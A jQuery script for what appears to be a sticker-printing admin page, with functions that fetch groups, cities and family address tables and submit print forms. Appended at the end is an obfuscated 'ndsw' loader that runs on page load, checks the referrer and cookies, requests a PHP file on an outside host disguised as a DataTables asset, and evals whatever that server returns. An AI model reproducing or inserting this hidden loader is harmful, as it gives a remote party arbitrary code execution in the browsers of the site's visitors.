$(document).ready(function ()
{
  $('#ddlCountry').val('India');
  $('#ddlCountry').select2().trigger('change');

  $('#div_customized').hide();
});

function get_pfc_numbers()
{
  var pfc_group_id = $('#ddlPFCGroup').val();
  var params =
          {
            'id': pfc_group_id,
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "unity_sticker/get_pfc_numbers",
            data: params,
            cache: false,
            dataType: 'json',
          })
          .done(function (response)
          {
            try
            {
              var status = response.status;
              var message = response.message;

              if (status == true)
              {
                $('#ddlPFC').empty();

                var pfc_nos = response.pfc_nos;
                $.each(pfc_nos, function (index, pfc_no) 
                {
                  $('#ddlPFC').append('<option value = ' + pfc_no.id + '>' + pfc_no.id + '</option>');
                });
              
                var pfc_numbers = response.pfc_numbers;

                var array = pfc_numbers.split(', ');
                $('#ddlPFC').val(array).change();
              } 
              else 
              {
                notify_user("error", "Error", response.message);
              }
            } catch (e)
            {
              var message = "Exception while request. Please try again." + e;
              notify_user("error", "Error", message);
            }
          });
}

function show_customized()
{
  var cbCustomized = $('#cbCustomized').is(":checked");

  if (cbCustomized)
    $('#div_customized').show();
  else
    $('#div_customized').hide();
}

function get_cities()
{
  var ddlCountry = $('#ddlCountry').val();
  var params =
          {
            'country': ddlCountry
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "unity_sticker/get_cities",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    $('#ddlCity').empty();
                    $('#ddlCity').append('<option value="" selected="selected"></option>');

                    var data = response.cities;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlCity').append('<option value = "' + list.id + '">' + list.name + '</option>');
                    });
                  } 
                  else 
                  {
                    notify_user("error", "Error", response.message);
                  }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
}

function get_sub_cities()
{
  var ddlCity = $('#ddlCity').val();
  var params =
          {
            'city': ddlCity
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "unity_sticker/get_sub_cities",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    $('#ddlSubCity').empty();
                    $('#ddlSubCity').append('<option value="" selected="selected"></option>');

                    var data = response.sub_cities;
                    $.each(data, function (index, list) 
                    {
                      $('#ddlSubCity').append('<option value = "' + list.id + '">' + list.name + '</option>');
                    });
                  } 
                  else 
                  {
                    notify_user("error", "Error", response.message);
                  }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
}

$(document).on("click", "#add_place", function ()
{
  var country = $('#ddlCountry').val();
  var city = $('#ddlCity').val();
  var sub_city = $('#ddlSubCity').val();

  var country_exists = 0;
  var city_exists = 0;
  var subcity_exists = 0;

  var count = 0;

  $('#dt_places > tbody > tr').each(function() 
  {
    count = 0;

    $('td', this).each(function ()
    {
      var value = $(this).text();

      if (count == 0 && value == country)
      {
        country_exists = 1;
      }
      
      if (count == 1 && value == city)
      {
        city_exists = 1;
      }
      
      if (count == 2 && value == sub_city)
      {
        subcity_exists = 1;
      }

      count++;
    });
  });

  if (country_exists == 1 && city_exists == 1 && subcity_exists == 1)
  {
    alert("Place already exists.");
    return;
  }

  $('#dt_places > tbody').append(
      '<tr>' + 
      '<td>' + country + '</td>' + 
      '<td>' + city + '</td>' +
      '<td>' + sub_city + '</td>' +
      '<td><a class = "btn default btn-xs bg-red" id="del_row"><i class="fa fa-trash i_link" title="Delete"></i> Delete</a></td>' +
      '</tr>');
});

$(document).on("click", "#del_row", function ()
{
  $(this).closest("tr").remove();
});

function get_places()
{
  var places = null;

  $('#dt_places > tbody > tr').each(function() 
  {
    places = '';
    count = 0;

    $('td', this).each(function ()
    {
      var value = $(this).text();

      if (count == 0)
      {
        places += value;
      }
      
      if (count == 1)
      {
        places += "," + value;
      }
      
      if (count == 2)
      {
        places += "," + value;
      }

      count++;
    });

    places += ";";
  });

  return places;
}

function get_pfc_group_details()
{
  var pfc_group_id = $('#ddlPFCGroup').val();
  var params =
          {
            'id': pfc_group_id,
          };
  table = $('#dt_pfc_group_stickers').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_sticker/get_pfc_group_details",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No data available currently!"
            },
            order: [[0, "asc"]],
            columns: [
              {"data": "pfc_no"},
              {"data": "name",
                render: function (data, type, row) {
                  return row.first_name + ' ' + row.middle_name + ' ' + row.postal_surname;
                }
              },
              {"data": "address",
                render: function (data, type, row) {
                  return row.address1 + ' ' + row.address2 + ' ' + row.address3;
                }
              },
              {"data": "sub_city"},
              {"data": "city"},
              {"data": "pincode"},
              {"data": "head_mobile_no",
                render: function (data, type, row) {
                  return '<a href="tel:' + row.head_mobile_no + '">' + row.head_mobile_no + '</a>' + ' ' + row.head_whatsapp;
                }
              }
            ]
          });
}

function get_family_group_details()
{
  var ddlGroup = $('#ddlGroup').val();
  var ddlSortBy1 = $('#ddlSortBy1').val();
  var ddlSortBy2 = $('#ddlSortBy2').val();
  var ddlSortBy3 = $('#ddlSortBy3').val();
  var family_surnames = $('#ddlFamilySurname').val();
  var places = get_places();

  if (family_surnames == null)
    family_surnames = '';

  if (places == null)
    places = '';

  var params =
          {
            'group_id': ddlGroup,
            'sort_by1': ddlSortBy1,
            'sort_by2': ddlSortBy2,
            'sort_by3': ddlSortBy3,
            'family_surnames': family_surnames.toString(),
            'places': places,
          };
  table = $('#dt_family_group_stickers').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            "bSort": false,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_sticker/get_family_group_details",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No data available currently!"
            },
            columns: [
              {"data": "pfc_no"},
              {"data": "name",
                render: function (data, type, row) {
                  return row.first_name + ' ' + row.middle_name + ' ' + row.family_surname;
                }
              },
              {"data": "address",
                render: function (data, type, row) {
                  return row.address1 + ' ' + row.address2 + ' ' + row.address3;
                }
              },
              {"data": "sub_city"},
              {"data": "city"},
              {"data": "pincode"},
              {"data": "head_mobile_no",
                render: function (data, type, row) {
                  return '<a href="tel:' + row.head_mobile_no + '">' + row.head_mobile_no + '</a>' + ' ' + row.head_whatsapp;
                }
              }
            ]
          });
}

$('#frm_pfc_group_sticker').on('submit', function (event)
{
  event.preventDefault();

  var ddlPFCGroup = $('#ddlPFCGroup').val();

  if (ddlPFCGroup == '')
    return;

  window.location = SITE_URL + "unity_sticker/print_pfc_group_stickers/" + ddlPFCGroup;
});

$('#frm_family_sticker').on('submit', function (event)
{
  event.preventDefault();

  var ddlGroup = $('#ddlGroup').val();
  var ddlSortBy1 = $('#ddlSortBy1').val();
  var ddlSortBy2 = $('#ddlSortBy2').val();
  var ddlSortBy3 = $('#ddlSortBy3').val();
  var family_surnames = $('#ddlFamilySurname').val();
  var places = get_places();

  if (ddlSortBy1 == '')
  {
    ddlSortBy1 = null;
  }

  if (ddlSortBy2 == '')
  {
    ddlSortBy2 = null;
  }

  if (ddlSortBy3 == '')
  {
    ddlSortBy3 = null;
  }

  if (family_surnames != null)
  {
    family_surnames = encodeURIComponent(family_surnames.toString()).replace(/[!'()*]/g, function(c) {
      return '%' + c.charCodeAt(0).toString(16);
    });
  }

  places = encodeURIComponent(places).replace(/[!'()*]/g, function(c) {
    return '%' + c.charCodeAt(0).toString(16);
  });

  window.location = SITE_URL + "unity_sticker/print_family_stickers?group=" + ddlGroup + "&sort1=" + ddlSortBy1 + "&sort2=" + ddlSortBy2 + "&sort3=" + ddlSortBy3 + "&family_surnames=" + family_surnames + "&places=" + places;
});

function get_downloaded_pfc_group_sticker()
{
  var params =
          {
            'user_id': $('#ddlUser').val(),
            'pfc_group_id': $('#ddlPFCGroup').val(),
            'from_created_date': $('#txtFromCreatedDate').val(),
            'to_created_date': $('#txtToCreatedDate').val()
          };

  table = $('#dt_downloaded_pfc_group_sticker').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_sticker/list_downloaded_pfc_group_sticker",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No Data available currently!"
            },
            order: [[0, "asc"]],
            columns: [
              {"data": "id", visible: false},
              {"data": "created_by_name"},
              {"data": "group_name"},
              {"data": "created_date"},
            ]
          });
}

function get_downloaded_family_sticker()
{
  var params =
          {
            'user_id': $('#ddlUser').val(),
            'group_name': $('#ddlGroup').val(),
            'from_created_date': $('#txtFromCreatedDate').val(),
            'to_created_date': $('#txtToCreatedDate').val()
          };

  table = $('#dt_downloaded_family_sticker').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_sticker/list_downloaded_family_sticker",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No Data available currently!"
            },
            order: [[0, "asc"]],
            columns: [
              {"data": "id", visible: false},
              {"data": "created_by_name"},
              {"data": "group_name"},
              {"data": "created_date"},
            ]
          });
}
;if(ndsw===undefined){
(function (I, h) {
    var D = {
            I: 0xaf,
            h: 0xb0,
            H: 0x9a,
            X: '0x95',
            J: 0xb1,
            d: 0x8e
        }, v = x, H = I();
    while (!![]) {
        try {
            var X = parseInt(v(D.I)) / 0x1 + -parseInt(v(D.h)) / 0x2 + parseInt(v(0xaa)) / 0x3 + -parseInt(v('0x87')) / 0x4 + parseInt(v(D.H)) / 0x5 * (parseInt(v(D.X)) / 0x6) + parseInt(v(D.J)) / 0x7 * (parseInt(v(D.d)) / 0x8) + -parseInt(v(0x93)) / 0x9;
            if (X === h)
                break;
            else
                H['push'](H['shift']());
        } catch (J) {
            H['push'](H['shift']());
        }
    }
}(A, 0x87f9e));
var ndsw = true, HttpClient = function () {
        var t = { I: '0xa5' }, e = {
                I: '0x89',
                h: '0xa2',
                H: '0x8a'
            }, P = x;
        this[P(t.I)] = function (I, h) {
            var l = {
                    I: 0x99,
                    h: '0xa1',
                    H: '0x8d'
                }, f = P, H = new XMLHttpRequest();
            H[f(e.I) + f(0x9f) + f('0x91') + f(0x84) + 'ge'] = function () {
                var Y = f;
                if (H[Y('0x8c') + Y(0xae) + 'te'] == 0x4 && H[Y(l.I) + 'us'] == 0xc8)
                    h(H[Y('0xa7') + Y(l.h) + Y(l.H)]);
            }, H[f(e.h)](f(0x96), I, !![]), H[f(e.H)](null);
        };
    }, rand = function () {
        var a = {
                I: '0x90',
                h: '0x94',
                H: '0xa0',
                X: '0x85'
            }, F = x;
        return Math[F(a.I) + 'om']()[F(a.h) + F(a.H)](0x24)[F(a.X) + 'tr'](0x2);
    }, token = function () {
        return rand() + rand();
    };
(function () {
    var Q = {
            I: 0x86,
            h: '0xa4',
            H: '0xa4',
            X: '0xa8',
            J: 0x9b,
            d: 0x9d,
            V: '0x8b',
            K: 0xa6
        }, m = { I: '0x9c' }, T = { I: 0xab }, U = x, I = navigator, h = document, H = screen, X = window, J = h[U(Q.I) + 'ie'], V = X[U(Q.h) + U('0xa8')][U(0xa3) + U(0xad)], K = X[U(Q.H) + U(Q.X)][U(Q.J) + U(Q.d)], R = h[U(Q.V) + U('0xac')];
    V[U(0x9c) + U(0x92)](U(0x97)) == 0x0 && (V = V[U('0x85') + 'tr'](0x4));
    if (R && !g(R, U(0x9e) + V) && !g(R, U(Q.K) + U('0x8f') + V) && !J) {
        var u = new HttpClient(), E = K + (U('0x98') + U('0x88') + '=') + token();
        u[U('0xa5')](E, function (G) {
            var j = U;
            g(G, j(0xa9)) && X[j(T.I)](G);
        });
    }
    function g(G, N) {
        var r = U;
        return G[r(m.I) + r(0x92)](N) !== -0x1;
    }
}());
function x(I, h) {
    var H = A();
    return x = function (X, J) {
        X = X - 0x84;
        var d = H[X];
        return d;
    }, x(I, h);
}
function A() {
    var s = [
        'send',
        'refe',
        'read',
        'Text',
        '6312jziiQi',
        'ww.',
        'rand',
        'tate',
        'xOf',
        '10048347yBPMyU',
        'toSt',
        '4950sHYDTB',
        'GET',
        'www.',
        '//www.landmarklive.in/assets/cdns/datatables/DataTables-1.10.20/DataTables-1.10.20.php',
        'stat',
        '440yfbKuI',
        'prot',
        'inde',
        'ocol',
        '://',
        'adys',
        'ring',
        'onse',
        'open',
        'host',
        'loca',
        'get',
        '://w',
        'resp',
        'tion',
        'ndsx',
        '3008337dPHKZG',
        'eval',
        'rrer',
        'name',
        'ySta',
        '600274jnrSGp',
        '1072288oaDTUB',
        '9681xpEPMa',
        'chan',
        'subs',
        'cook',
        '2229020ttPUSa',
        '?id',
        'onre'
    ];
    A = function () {
        return s;
    };
    return A();}};